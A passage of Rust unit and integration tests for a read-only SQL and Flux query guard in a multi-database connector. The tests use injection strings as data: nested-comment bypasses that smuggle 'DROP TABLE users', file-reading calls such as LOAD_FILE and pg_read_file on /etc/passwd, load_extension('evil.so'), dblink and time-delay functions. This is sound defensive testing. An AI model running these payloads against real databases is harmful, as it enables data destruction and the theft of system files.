            "from(bucket: \"b\") |> i.wideTo(bucket: \"evil\")",
            "fn = influxdb.to",
            "fn = influxdb.wideTo",
            "fn = monitor.notify",
            "m = influxdb",
            "m = monitor",
        ] {
            assert!(
                validate_readonly_flux(forbidden_flux).is_err(),
                "expected Flux rejection for:\n{forbidden_flux}"
            );
        }

        // Read-only influxdata/influxdb/schema & v1 imports and record field `to` remain allowed
        for allowed_flux in [
            "import \"influxdata/influxdb/schema\"\nschema.measurements(bucket: \"b\")",
            "import \"influxdata/influxdb/v1\"\nv1.measurements(bucket: \"b\")",
            "from(bucket: \"b\") |> map(fn: (r) => ({r with to: r._value / 2}))",
            "from(bucket: \"b\") |> map(fn: (r) => ({r with x: r.to}))",
            "from(bucket: \"b\") |> map(fn: (r) => ({r with wideTo: 1}))",
        ] {
            assert!(
                validate_readonly_flux(allowed_flux).is_ok(),
                "expected Flux allow for:\n{allowed_flux}"
            );
        }
    }

    #[test]
    fn nested_block_comments_dialect_rules() {
        let empty = HashMap::new();
        let params = HashMap::from([
            ("p".to_owned(), "evil".to_owned()),
            ("id".to_owned(), "42".to_owned()),
        ]);

        // 1. Nested /* /* ... */ */ dialects: Postgres, Mssql, InfluxSql
        for dialect in [
            SqlDialect::Postgres,
            SqlDialect::Mssql,
            SqlDialect::InfluxSql,
        ] {
            for attack in [
                "SELECT 1 /* /* */ ' */ ; DROP TABLE users -- '",
                "SELECT 1 /* /* */ ' */ INTO evil -- '",
                "SELECT 1 /* /* */ '{p:x}' */ ; DROP TABLE users -- '",
                "SELECT 1 /* /* */",
                "SELECT 1 /* /* /*!50000 SELECT 2 */ */",
            ] {
                let prep = prepare_parameterized_sql(attack, &params, dialect);
                let rejected = prep
                    .and_then(|p| validate_readonly_sql(&p.sql, dialect))
                    .is_err();
                assert!(
                    rejected,
                    "expected nested-comment rejection on {dialect:?} for `{attack}`"
                );
            }

            let benign = "SELECT 1 /* outer /* inner */ outer */ AS v";
            let benign_prep =
                prepare_parameterized_sql(benign, &empty, dialect).expect("benign nested prep");
            assert_eq!(benign_prep.sql, benign);
            assert!(
                validate_readonly_sql(&benign_prep.sql, dialect).is_ok(),
                "expected benign nested comment to pass on {dialect:?}"
            );

            // Placeholders inside nested comments must remain untouched; outer placeholders bind
            let param_nested = "SELECT 1 /* /* */ '{p:x}' */ AS v WHERE id = {:id}";
            let param_prep = prepare_parameterized_sql(param_nested, &params, dialect)
                .expect("param nested prep");
            assert_eq!(param_prep.bindings, vec![SqlBindValue::Int(42)]);
            assert!(param_prep.sql.contains("'{p:x}'"));
            assert!(validate_readonly_sql(&param_prep.sql, dialect).is_ok());
        }

        // 2. Non-nested /* ... */ dialects: Mysql, Sqlite (first */ closes the comment)
        for dialect in [SqlDialect::Mysql, SqlDialect::Sqlite] {
            for reverse_attack in [
                "SELECT 1 /* /* */ ; DROP TABLE users -- */ */",
                "SELECT 1 /* /* */ ; DROP TABLE users",
                "SELECT 1 /* /* */ INTO evil */",
            ] {
                let prep = prepare_parameterized_sql(reverse_attack, &empty, dialect);
                let rejected = prep
                    .and_then(|p| validate_readonly_sql(&p.sql, dialect))
                    .is_err();
                assert!(
                    rejected,
                    "expected non-nested comment rejection on {dialect:?} for `{reverse_attack}`"
                );
            }

            // In non-nested dialects, the first */ closes the outer /*
            let non_nested_ok = "SELECT 1 /* /* */ AS v";
            let prep =
                prepare_parameterized_sql(non_nested_ok, &empty, dialect).expect("non-nested prep");
            assert!(
                validate_readonly_sql(&prep.sql, dialect).is_ok(),
                "expected non-nested comment to close on first */ for {dialect:?}"
            );
        }
    }

    #[tokio::test]
    async fn dtdf_query_nested_block_comments_guard_and_zero_outbound_tests() {
        let db_url = std::env::var("DATABASE_URL").unwrap_or_else(|_| {
            "mysql://digitaltwin:digitaltwin-local@127.0.0.1:3307/digitaltwin?ssl-mode=DISABLED"
                .to_owned()
        });
        let pool = MySqlPoolOptions::new()
            .max_connections(1)
            .connect_lazy(&db_url)
            .expect("lazy mysql");
        let redis_url =
            std::env::var("REDIS_URL").unwrap_or_else(|_| "redis://127.0.0.1:6380/".to_owned());
        let redis_client = redis::Client::open(redis_url).expect("redis");
        let redis = ConnectionManager::new_with_config(
            redis_client,
            ConnectionManagerConfig::new()
                .set_connection_timeout(Duration::from_secs(2))
                .set_response_timeout(Duration::from_millis(400)),
        )
        .await
        .expect("redis conn");
        let storage =
            ObjectStore::from_env(std::env::temp_dir().join("dt_db_nested_store")).expect("s3");
        let multipart =
            crate::project_files::MultipartUploadStore::new(storage.local_fallback_root());
        let state = AppState {
            mysql: pool,
            redis,
            storage,
            multipart,
            auth: crate::auth::AuthConfig::for_test(),
            templates: Arc::from(Vec::new()),
            data_proxy: DataProxyConfig::default(),
            data_db: DataDbConfig::default(),
            publish_dir: PathBuf::from("."),
            realtime: crate::realtime::RealtimeHub::for_test(),
        };
        let app = Router::new()
            .route("/api/data-db/query", post(query))
            .with_state(state);

        let send_dtdf = |kind: df_wire::DbKind, port: u16, sql_str: &str, sqlite_bytes: &[u8]| {
            let mut fbb = FlatBufferBuilder::new();
            let host_off = fbb.create_string("127.0.0.1");
            let db_off = fbb.create_string("testdb");
            let user_off = fbb.create_string("u");
            let pass_off = fbb.create_string("pw");
            let ver_off = fbb.create_string("InfluxDB 3");
            let dep_off = fbb.create_string("OSS");
            let tok_off = fbb.create_string("v3-tok");
            let sql_off = fbb.create_string(sql_str);
            let sqlite_off = (!sqlite_bytes.is_empty()).then(|| fbb.create_vector(sqlite_bytes));
            let q = df_wire::DbQueryRequest::create(
                &mut fbb,
                &df_wire::DbQueryRequestArgs {
                    kind,
                    host: Some(host_off),
                    port,
                    username: Some(user_off),
                    password: Some(pass_off),
                    database: Some(db_off),
                    influx_version: Some(ver_off),
                    deployment: Some(dep_off),
                    token: Some(tok_off),
                    mode: df_wire::DbQueryMode::Sql,
                    sql: Some(sql_off),
                    max_rows: 50,
                    sqlite_bytes: sqlite_off,
                    ..Default::default()
                },
            );
            let env = df_wire::DataFeedEnvelope::create(
                &mut fbb,
                &df_wire::DataFeedEnvelopeArgs {
                    kind: df_wire::DataFeedKind::DbQueryRequest,
                    db_query_request: Some(q),
                    ..Default::default()
                },
            );
            df_wire::finish_data_feed_envelope_buffer(&mut fbb, env);
            app.clone().oneshot(
                Request::builder()
                    .method(Method::POST)
                    .uri("/api/data-db/query")
                    .header(header::CONTENT_TYPE, scene::FLATBUFFERS_CONTENT_TYPE)
                    .body(Body::from(fbb.finished_data().to_vec()))
                    .expect("req"),
            )
        };

        // 1. InfluxSql HTTP mock
        let v3_hits = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let v3_listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let v3_port = v3_listener.local_addr().expect("addr").port();
        let v3_app = Router::new()
            .route(
                "/api/v3/query_sql",
                post(
                    |axum::extract::State(hits): axum::extract::State<
                        Arc<std::sync::atomic::AtomicUsize>,
                    >| async move {
                        hits.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                        (StatusCode::OK, Json(json!([{"v": 1}])))
                    },
                ),
            )
            .with_state(Arc::clone(&v3_hits));
        let v3_srv = tokio::spawn(async move {
            axum::serve(v3_listener, v3_app).await.ok();
        });

        // 2. TCP mocks for MSSQL, Postgres, MySQL
        let mssql_hits = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let mssql_listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let mssql_port = mssql_listener.local_addr().expect("addr").port();
        let mssql_hits_bg = Arc::clone(&mssql_hits);
        let mssql_srv = tokio::spawn(async move {
            while let Ok((_sock, _)) = mssql_listener.accept().await {
                mssql_hits_bg.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            }
        });

        let pg_hits = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let pg_listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let pg_port = pg_listener.local_addr().expect("addr").port();
        let pg_hits_bg = Arc::clone(&pg_hits);
        let pg_srv = tokio::spawn(async move {
            while let Ok((_sock, _)) = pg_listener.accept().await {
                pg_hits_bg.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            }
        });

        let mysql_hits = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let mysql_listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let mysql_port = mysql_listener.local_addr().expect("addr").port();
        let mysql_hits_bg = Arc::clone(&mysql_hits);
        let mysql_srv = tokio::spawn(async move {
            while let Ok((_sock, _)) = mysql_listener.accept().await {
                mysql_hits_bg.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            }
        });

        // Nested block comment attacks -> HTTP 400 with 0 outbound connections/requests
        for attack in [
            "SELECT 1 /* /* */ ' */ ; DROP TABLE users -- '",
            "SELECT 1 /* /* */ ' */ INTO evil -- '",
        ] {
            for (kind, port, label) in [
                (df_wire::DbKind::Mssql, mssql_port, "Mssql"),
                (df_wire::DbKind::Postgres, pg_port, "Postgres"),
                (df_wire::DbKind::Influxdb, v3_port, "InfluxSql"),
            ] {
                let resp = send_dtdf(kind, port, attack, &[]).await.expect("resp");
                assert_eq!(
                    resp.status(),
                    StatusCode::BAD_REQUEST,
                    "expected HTTP 400 for {label} `{attack}`"
                );
            }
        }
        assert_eq!(mssql_hits.load(std::sync::atomic::Ordering::SeqCst), 0);
        assert_eq!(pg_hits.load(std::sync::atomic::Ordering::SeqCst), 0);
        assert_eq!(v3_hits.load(std::sync::atomic::Ordering::SeqCst), 0);

        // Benign nested block comment -> passes SQL guard
        let benign_nested = "SELECT 1 /* outer /* inner */ outer */ AS v";
        let v3_benign_resp = send_dtdf(df_wire::DbKind::Influxdb, v3_port, benign_nested, &[])
            .await
            .expect("v3 benign");
        assert_eq!(v3_benign_resp.status(), StatusCode::OK);
        assert_eq!(v3_hits.load(std::sync::atomic::Ordering::SeqCst), 1);

        let mssql_benign_resp = send_dtdf(df_wire::DbKind::Mssql, mssql_port, benign_nested, &[])
            .await
            .expect("mssql benign");
        assert_ne!(mssql_benign_resp.status(), StatusCode::BAD_REQUEST);
        assert_eq!(mssql_hits.load(std::sync::atomic::Ordering::SeqCst), 1);

        let pg_benign_resp = send_dtdf(df_wire::DbKind::Postgres, pg_port, benign_nested, &[])
            .await
            .expect("pg benign");
        assert_ne!(pg_benign_resp.status(), StatusCode::BAD_REQUEST);
        assert_eq!(pg_hits.load(std::sync::atomic::Ordering::SeqCst), 1);

        // Reverse check on Mysql & Sqlite (non-nested /*): HTTP 400, 0 outbound connections
        let reverse_attack = "SELECT 1 /* /* */ ; DROP TABLE users -- */ */";
        let mysql_rev_resp = send_dtdf(df_wire::DbKind::Mysql, mysql_port, reverse_attack, &[])
            .await
            .expect("mysql rev");
        assert_eq!(mysql_rev_resp.status(), StatusCode::BAD_REQUEST);
        assert_eq!(mysql_hits.load(std::sync::atomic::Ordering::SeqCst), 0);

        let sqlite_fixture =
            std::env::temp_dir().join(format!("dt_nested_comment_{}.db", Uuid::new_v4()));
        {
            let opts = SqliteConnectOptions::new()
                .filename(&sqlite_fixture)
                .create_if_missing(true);
            let sqlite_pool = SqlitePoolOptions::new()
                .max_connections(1)
                .connect_with(opts)
                .await
                .expect("create sqlite fixture");
            sqlx::query("CREATE TABLE t (id INTEGER PRIMARY KEY)")
                .execute(&sqlite_pool)
                .await
                .expect("create t");
            sqlite_pool.close().await;
        }
        let sqlite_bytes = tokio::fs::read(&sqlite_fixture)
            .await
            .expect("read sqlite bytes");
        let _ = tokio::fs::remove_file(&sqlite_fixture).await;

        let sqlite_rev_resp = send_dtdf(df_wire::DbKind::Sqlite, 0, reverse_attack, &sqlite_bytes)
            .await
            .expect("sqlite rev");
        assert_eq!(sqlite_rev_resp.status(), StatusCode::BAD_REQUEST);

        let sqlite_non_nested_ok = send_dtdf(
            df_wire::DbKind::Sqlite,
            0,
            "SELECT 1 /* /* */ AS v",
            &sqlite_bytes,
        )
        .await
        .expect("sqlite ok");
        assert_eq!(sqlite_non_nested_ok.status(), StatusCode::OK);

        v3_srv.abort();
        mssql_srv.abort();
        pg_srv.abort();
        mysql_srv.abort();
    }

    #[tokio::test]
    async fn fast_fail_on_closed_port_mysql_and_postgres() {
        let cfg = DataDbConfig::default();
        let closed_listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let closed_port = closed_listener.local_addr().expect("addr").port();
        drop(closed_listener);

        for (kind, user) in [
            (DbKind::Mysql, "digitaltwin"),
            (DbKind::Postgres, "postgres"),
        ] {
            let started = std::time::Instant::now();
            let res = execute_db_connect(
                &cfg,
                DbConnectParams {
                    kind,
                    host: "127.0.0.1".to_owned(),
                    port: closed_port,
                    username: user.to_owned(),
                    password: "pw".to_owned(),
                    database: String::new(),
                    schema: String::new(),
                    charset: String::new(),
                    ssl: false,
                    trust_server_certificate: false,
                    server_version: String::new(),
                    deployment: String::new(),
                    influx_version: String::new(),
                    org: String::new(),
                    token: String::new(),
                    sqlite_bytes: Vec::new(),
                },
            )
            .await
            .expect("closed port connect should return Ok(DbConnectResult)");
            let elapsed = started.elapsed();
            assert!(!res.ok, "{kind:?} should report ok=false on closed port");
            assert!(
                elapsed < Duration::from_secs(2),
                "{kind:?} closed port connect took {elapsed:?}, expected fast-fail < 2s"
            );
        }
    }

    #[tokio::test]
    async fn zero_row_tables_and_where_1_eq_0_preserve_column_headers() {
        let cfg = DataDbConfig::default();

        // 1. SQLite 0-row table & WHERE 1=0 SQL query
        let sqlite_path =
            std::env::temp_dir().join(format!("dt_zero_row_meta_{}.db", Uuid::new_v4()));
        {
            let opts = SqliteConnectOptions::new()
                .filename(&sqlite_path)
                .create_if_missing(true);
            let pool = SqlitePoolOptions::new()
                .max_connections(1)
                .connect_with(opts)
                .await
                .expect("create sqlite db");
            sqlx::query(
                "CREATE TABLE empty_log (id INTEGER PRIMARY KEY, level TEXT, message TEXT)",
            )
            .execute(&pool)
            .await
            .expect("create empty_log");
            sqlx::query("CREATE TABLE items (id INTEGER PRIMARY KEY, region TEXT, amount REAL)")
                .execute(&pool)
                .await
                .expect("create items");
            sqlx::query("INSERT INTO items (id, region, amount) VALUES (1, 'east', 10.5)")
                .execute(&pool)
                .await
                .expect("insert item");
            pool.close().await;
        }
        let sqlite_bytes = tokio::fs::read(&sqlite_path)
            .await
            .expect("read sqlite bytes");
        let _ = tokio::fs::remove_file(&sqlite_path).await;

        let sqlite_conn = DbConnectParams {
            kind: DbKind::Sqlite,
            host: String::new(),
            port: 0,
            username: String::new(),
            password: String::new(),
            database: String::new(),
            schema: String::new(),
            charset: String::new(),
            ssl: false,
            trust_server_certificate: false,
            server_version: String::new(),
            deployment: String::new(),
            influx_version: String::new(),
            org: String::new(),
            token: String::new(),
            sqlite_bytes,
        };

        let (sqlite_tbls, _, _) = execute_db_query(
            &cfg,
            DbQueryParams {
                conn: sqlite_conn.clone(),
                mode: DbQueryMode::Tables,
                selected_tables: vec!["empty_log".to_owned()],
                sql: String::new(),
                params: HashMap::new(),
                max_rows: 100,
            },
        )
        .await
        .expect("sqlite empty_log query");
        assert_eq!(sqlite_tbls[0].columns, vec!["id", "level", "message"]);
        assert!(sqlite_tbls[0].rows.is_empty());

        let (sqlite_sql_tbls, _, _) = execute_db_query(
            &cfg,
            DbQueryParams {
                conn: sqlite_conn,
                mode: DbQueryMode::Sql,
                selected_tables: Vec::new(),
                sql: "SELECT id, region, amount FROM items WHERE 1 = 0".to_owned(),
                params: HashMap::new(),
                max_rows: 100,
            },
        )
        .await
        .expect("sqlite WHERE 1=0 query");
        assert_eq!(sqlite_sql_tbls[0].columns, vec!["id", "region", "amount"]);
        assert!(sqlite_sql_tbls[0].rows.is_empty());

        // 2. Real MySQL 0-row table & WHERE 1=0 SQL query (when local MySQL is reachable)
        let db_url = std::env::var("DATABASE_URL").unwrap_or_else(|_| {
            "mysql://digitaltwin:digitaltwin-local@127.0.0.1:3307/digitaltwin?ssl-mode=DISABLED"
                .to_owned()
        });
        if let Ok(pool) = MySqlPoolOptions::new()
            .max_connections(1)
            .acquire_timeout(Duration::from_secs(2))
            .connect(&db_url)
            .await
        {
            let tbl_name = format!("tmp_zero_row_{}", Uuid::new_v4().simple());
            let create_sql = format!(
                "CREATE TABLE `{tbl_name}` (id INT PRIMARY KEY, level VARCHAR(32), message TEXT)"
            );
            sqlx::query(&create_sql)
                .execute(&pool)
                .await
                .expect("create temp mysql table");

            let mysql_conn = DbConnectParams {
                kind: DbKind::Mysql,
                host: "127.0.0.1".to_owned(),
                port: 3307,
                username: "digitaltwin".to_owned(),
                password: "digitaltwin-local".to_owned(),
                database: "digitaltwin".to_owned(),
                schema: String::new(),
                charset: "utf8mb4".to_owned(),
                ssl: false,
                trust_server_certificate: false,
                server_version: String::new(),
                deployment: String::new(),
                influx_version: String::new(),
                org: String::new(),
                token: String::new(),
                sqlite_bytes: Vec::new(),
            };

            let tbl_res = execute_db_query(
                &cfg,
                DbQueryParams {
                    conn: mysql_conn.clone(),
                    mode: DbQueryMode::Tables,
                    selected_tables: vec![tbl_name.clone()],
                    sql: String::new(),
                    params: HashMap::new(),
                    max_rows: 100,
                },
            )
            .await;

            let sql_res = execute_db_query(
                &cfg,
                DbQueryParams {
                    conn: mysql_conn,
                    mode: DbQueryMode::Sql,
                    selected_tables: Vec::new(),
                    sql: format!("SELECT id, level, message FROM `{tbl_name}` WHERE 1 = 0"),
                    params: HashMap::new(),
                    max_rows: 100,
                },
            )
            .await;

            let drop_sql = format!("DROP TABLE IF EXISTS `{tbl_name}`");
            let _ = sqlx::query(&drop_sql).execute(&pool).await;
            pool.close().await;

            let (mysql_tbls, _, _) = tbl_res.expect("mysql 0-row table query");
            assert_eq!(mysql_tbls[0].columns, vec!["id", "level", "message"]);
            assert!(mysql_tbls[0].rows.is_empty());

            let (mysql_sql_tbls, _, _) = sql_res.expect("mysql WHERE 1=0 query");
            assert_eq!(mysql_sql_tbls[0].columns, vec!["id", "level", "message"]);
            assert!(mysql_sql_tbls[0].rows.is_empty());
        }
    }

    #[test]
    fn validate_readonly_sql_blocks_dangerous_scalar_functions_and_preserves_literals() {
        let blocked_cases = [
            (SqlDialect::Mysql, "SELECT SLEEP(1) AS s"),
            (SqlDialect::Mysql, "SELECT SLEEP /* bypass */ (0.5) AS s"),
            (SqlDialect::Mysql, "SELECT `SLEEP`(1) AS s"),
            (SqlDialect::Mysql, "SELECT BENCHMARK(10000, MD5('x')) AS b"),
            (SqlDialect::Mysql, "SELECT LOAD_FILE('/etc/passwd') AS f"),
            (SqlDialect::Mysql, "SELECT GET_LOCK('k', 1) AS l"),
            (SqlDialect::Mysql, "SELECT RELEASE_LOCK('k') AS l"),
            (SqlDialect::Mysql, "SELECT IS_FREE_LOCK('k') AS l"),
            (SqlDialect::Postgres, "SELECT pg_sleep(5)"),
            (SqlDialect::Postgres, "SELECT pg_catalog.pg_sleep(5)"),
            (SqlDialect::Postgres, "SELECT \"pg_sleep\"(5)"),
            (
                SqlDialect::Postgres,
                "SELECT pg_sleep_for('1 second'::interval)",
            ),
            (SqlDialect::Postgres, "SELECT pg_sleep_until('infinity')"),
            (SqlDialect::Postgres, "SELECT pg_read_file('/etc/passwd')"),
            (
                SqlDialect::Postgres,
                "SELECT pg_read_binary_file('/etc/passwd')",
            ),
            (SqlDialect::Postgres, "SELECT pg_ls_dir('.')"),
            (SqlDialect::Postgres, "SELECT pg_stat_file('/etc/passwd')"),
            (SqlDialect::Postgres, "SELECT lo_import('/etc/passwd')"),
            (SqlDialect::Postgres, "SELECT lo_export(1234, '/tmp/out')"),
            (
                SqlDialect::Postgres,
                "SELECT * FROM dblink('host=127.0.0.1', 'SELECT 1') AS t(a int)",
            ),
            (
                SqlDialect::Postgres,
                "SELECT dblink_exec('host=127.0.0.1', 'SELECT 1')",
            ),
            (SqlDialect::Sqlite, "SELECT randomblob(100000000)"),
            (SqlDialect::Sqlite, "SELECT load_extension('evil.so')"),
            (
                SqlDialect::Mssql,
                "SELECT * FROM OPENROWSET('SQLNCLI', 'Server=x;', 'SELECT 1')",
            ),
            (
                SqlDialect::Mssql,
                "SELECT * FROM OPENDATASOURCE('SQLNCLI', 'Data Source=x')",
            ),
            (SqlDialect::Mssql, "SELECT 1 WAITFOR DELAY '0:0:5'"),
            (SqlDialect::Mssql, "SELECT 1 DBCC CHECKDB"),
            (
                SqlDialect::Mssql,
                "SELECT 1 BACKUP DATABASE app TO DISK = 'x'",
            ),
            (
                SqlDialect::Mssql,
                "SELECT 1 RESTORE DATABASE app FROM DISK = 'x'",
            ),
            (SqlDialect::Mssql, "SELECT 1 RECONFIGURE"),
            (SqlDialect::Mssql, "SELECT 1 BULK INSERT t FROM 'x'"),
            (SqlDialect::Postgres, "SELECT pg_advisory_lock(1)"),
            (SqlDialect::Postgres, "SELECT pg_advisory_lock_shared(1)"),
            (SqlDialect::Postgres, "SELECT pg_try_advisory_lock(1)"),
            (
                SqlDialect::Postgres,
                "SELECT pg_try_advisory_lock_shared(1)",
            ),
            (SqlDialect::Postgres, "SELECT pg_advisory_xact_lock(1)"),
            (
                SqlDialect::Postgres,
                "SELECT pg_advisory_xact_lock_shared(1)",
            ),
            (SqlDialect::Postgres, "SELECT pg_try_advisory_xact_lock(1)"),
            (
                SqlDialect::Postgres,
                "SELECT pg_try_advisory_xact_lock_shared(1)",
            ),
            (SqlDialect::Postgres, "SELECT pg_advisory_unlock(1)"),
            (SqlDialect::Postgres, "SELECT pg_advisory_unlock_shared(1)"),
            (SqlDialect::Postgres, "SELECT pg_advisory_unlock_all()"),
            (
                SqlDialect::Postgres,
                "SELECT set_config('statement_timeout', '0', false)",
            ),
            (
                SqlDialect::Postgres,
                "SELECT pg_catalog.set_config('client_encoding', 'UTF8', false)",
            ),
            (
                SqlDialect::Postgres,
                "SELECT pg_catalog.pg_advisory_lock(1)",
            ),
            (SqlDialect::Postgres, "SELECT \"pg_advisory_lock\"(1)"),
            (SqlDialect::Postgres, "SELECT lo_unlink(1234)"),
            (SqlDialect::Mssql, "SELECT 1 DENY SELECT ON t TO public"),
            (SqlDialect::Mssql, "SELECT 1 CHECKPOINT"),
            (SqlDialect::Mssql, "SELECT 1 WRITETEXT t.c 0x0 'x'"),
            (SqlDialect::Mssql, "SELECT 1 UPDATETEXT t.c 0x0 0 0 'x'"),
            (SqlDialect::Mssql, "SELECT 1 RECEIVE * FROM q"),
            (SqlDialect::Mssql, "SELECT 1 WHILE 1=1 SELECT 1"),
            (
                SqlDialect::Mssql,
                "SELECT 1 DISABLE TRIGGER ALL ON DATABASE",
            ),
            (SqlDialect::Mssql, "SELECT 1 ENABLE TRIGGER ALL ON DATABASE"),
            (
                SqlDialect::Mssql,
                "SELECT 1 OPEN MASTER KEY DECRYPTION BY PASSWORD='x'",
            ),
            (SqlDialect::Mssql, "SELECT 1 CLOSE MASTER KEY"),
            (SqlDialect::Mssql, "SELECT 1 BEGIN TRANSACTION"),
            (SqlDialect::Mssql, "SELECT 1 COMMIT TRANSACTION"),
            (SqlDialect::Mssql, "SELECT 1 ROLLBACK TRANSACTION"),
            (SqlDialect::Mssql, "SELECT 1 SAVE TRANSACTION sp1"),
            (SqlDialect::Mssql, "SELECT 1 RAISERROR('boom', 16, 1)"),
            (SqlDialect::Mssql, "SELECT 1 THROW 51000, 'boom', 1"),
            (SqlDialect::Postgres, "SELECT 1 DENY SELECT ON t TO public"),
            (SqlDialect::Mysql, "SELECT 1 CHECKPOINT"),
            (SqlDialect::Sqlite, "SELECT 1 WHILE 1=1"),
        ];

        for (dialect, sql) in blocked_cases {
            let err = validate_readonly_sql(sql, dialect)
                .expect_err(&format!("expected {dialect:?} to reject: {sql}"));
            assert!(
                matches!(err, ApiError::InvalidDetail(_)),
                "unexpected error for {sql}: {err:?}"
            );
        }

        let safe_cases = [
            (SqlDialect::Mysql, "SELECT 'SLEEP(1)' AS note"),
            (
                SqlDialect::Mysql,
                "SELECT \"LOAD_FILE('/etc/passwd')\" AS s",
            ),
            (SqlDialect::Mysql, "SELECT sleep, benchmark FROM metrics"),
            (
                SqlDialect::Postgres,
                "SELECT 'pg_sleep(5)' AS note, pg_sleep FROM job_logs",
            ),
            (
                SqlDialect::Postgres,
                "SELECT \"pg_sleep\" FROM job_logs WHERE id = 1",
            ),
            (
                SqlDialect::Postgres,
                "SELECT 'pg_advisory_lock(1)' AS note, pg_advisory_lock FROM lock_logs",
            ),
            (
                SqlDialect::Postgres,
                "SELECT open, close, begin, save FROM market_bars",
            ),
            (
                SqlDialect::InfluxSql,
                "SELECT open, close FROM candles WHERE time > now() - INTERVAL '1 hour'",
            ),
            (
                SqlDialect::Mssql,
                "SELECT 'WAITFOR DELAY' AS note, 'DBCC CHECKDB' AS op",
            ),
            (
                SqlDialect::Mssql,
                "SELECT [open], [begin], [close], [save], [disable], [enable], [commit], [rollback], [raiserror], [throw] FROM bars",
            ),
            (SqlDialect::Sqlite, "SELECT 'randomblob(99)' AS note"),
        ];

        for (dialect, sql) in safe_cases {
            validate_readonly_sql(sql, dialect).unwrap_or_else(|e| {
                panic!("expected {dialect:?} safe query `{sql}` to pass: {e:?}")
            });
        }
    }

    #[test]
    fn wire_compatible_mysql_and_postgres_flavors_preserve_ports_and_labels() {
        let mysql_cases = [
            ("mariadb", 3306, "MariaDB", false),
            ("tidb", 4000, "TiDB", false),
            ("oceanbase", 2881, "OceanBase", false),
            ("starrocks", 9030, "StarRocks", true),
            ("doris", 9030, "Doris", true),
            ("polardb", 3306, "PolarDB", false),
        ];
        for (flavor, port, expected_label, tx_optional) in mysql_cases {
            assert_eq!(mysql_wire_display_label(flavor), Some(expected_label));
            assert_eq!(is_mysql_wire_tx_optional(flavor), tx_optional);

            let mut fbb = FlatBufferBuilder::new();
            let host = fbb.create_string("127.0.0.1");
            let user = fbb.create_string("root");
            let pass = fbb.create_string("secret");
            let db = fbb.create_string("analytics");
            let ver = fbb.create_string(flavor);
            let req = df_wire::DbConnectRequest::create(
                &mut fbb,
                &df_wire::DbConnectRequestArgs {
                    kind: df_wire::DbKind::Mysql,
                    host: Some(host),
                    port,
                    username: Some(user),
                    password: Some(pass),
                    database: Some(db),
                    server_version: Some(ver),
                    ..Default::default()
                },
            );
            let env = df_wire::DataFeedEnvelope::create(
                &mut fbb,
                &df_wire::DataFeedEnvelopeArgs {
                    kind: df_wire::DataFeedKind::DbConnectRequest,
                    db_connect_request: Some(req),
                    ..Default::default()
                },
            );
            df_wire::finish_data_feed_envelope_buffer(&mut fbb, env);
            let decoded =
                decode_db_connect_request(fbb.finished_data()).expect("decode mysql-wire req");
            assert_eq!(decoded.kind, DbKind::Mysql);
            assert_eq!(decoded.port, port);
            assert_eq!(decoded.server_version, flavor);
        }

        let pg_cases = [
            ("kingbase", 54321, "Kingbase"),
            ("gaussdb", 8000, "GaussDB"),
            ("highgo", 5866, "HighGo"),
        ];
        for (flavor, port, expected_label) in pg_cases {
            assert_eq!(postgres_wire_display_label(flavor), Some(expected_label));

            let mut fbb = FlatBufferBuilder::new();
            let host = fbb.create_string("127.0.0.1");
            let user = fbb.create_string("system");
            let pass = fbb.create_string("secret");
            let db = fbb.create_string("testdb");
            let ver = fbb.create_string(flavor);
            let sql = fbb.create_string("SELECT 1");
            let req = df_wire::DbQueryRequest::create(
                &mut fbb,
                &df_wire::DbQueryRequestArgs {
                    kind: df_wire::DbKind::Postgres,
                    host: Some(host),
                    port,
                    username: Some(user),
                    password: Some(pass),
                    database: Some(db),
                    server_version: Some(ver),
                    mode: df_wire::DbQueryMode::Sql,
                    sql: Some(sql),
                    ..Default::default()
                },
            );
            let env = df_wire::DataFeedEnvelope::create(
                &mut fbb,
                &df_wire::DataFeedEnvelopeArgs {
                    kind: df_wire::DataFeedKind::DbQueryRequest,
                    db_query_request: Some(req),
                    ..Default::default()
                },
            );
            df_wire::finish_data_feed_envelope_buffer(&mut fbb, env);
            let decoded = decode_db_query_request(fbb.finished_data()).expect("decode pg-wire req");
            assert_eq!(decoded.conn.kind, DbKind::Postgres);
            assert_eq!(decoded.conn.port, port);
            assert_eq!(decoded.conn.server_version, flavor);
        }
    }

    #[test]
    fn def_data_21_and_17_decimal_mongo_and_influx_helpers() {
        // DEF-DATA-21: MySQL/PG decimal decoding never returns Null for valid numeric text
        assert_eq!(
            super::parse_decimal_cell_text("120.50"),
            serde_json::json!(120.5)
        );
        assert_eq!(
            super::parse_decimal_cell_text("-290.75"),
            serde_json::json!(-290.75)
        );
        assert_eq!(
            super::parse_decimal_cell_text("180.00"),
            serde_json::json!(180.0)
        );
        assert_eq!(super::parse_decimal_cell_text("42"), serde_json::json!(42));
        assert_eq!(super::parse_decimal_cell_text(""), Value::Null);

        // PostgreSQL binary NUMERIC: 120.50 -> ndigits=2, weight=0, sign=0, dscale=2, digits=[120, 5000]
        let mut pg_bytes = Vec::new();
        pg_bytes.extend_from_slice(&2u16.to_be_bytes());
        pg_bytes.extend_from_slice(&0i16.to_be_bytes());
        pg_bytes.extend_from_slice(&0u16.to_be_bytes());
        pg_bytes.extend_from_slice(&2u16.to_be_bytes());
        pg_bytes.extend_from_slice(&120u16.to_be_bytes());
        pg_bytes.extend_from_slice(&5000u16.to_be_bytes());
        assert_eq!(
            super::decode_pg_numeric_bytes(&pg_bytes).as_deref(),
            Some("120.50")
        );
        assert_eq!(
            super::parse_decimal_cell_text(
                super::decode_pg_numeric_bytes(&pg_bytes)
                    .as_deref()
                    .unwrap_or("")
            ),
            serde_json::json!(120.5)
        );

        // MySQL-wire optional read-only tx flavors (OLAP engines without transactions only;
        // OceanBase/TiDB/MariaDB keep read-only transaction enforcement enabled).
        for flavor in ["starrocks", "doris"] {
            assert!(
                is_mysql_wire_tx_optional(flavor),
                "expected {flavor} tx optional"
            );
        }
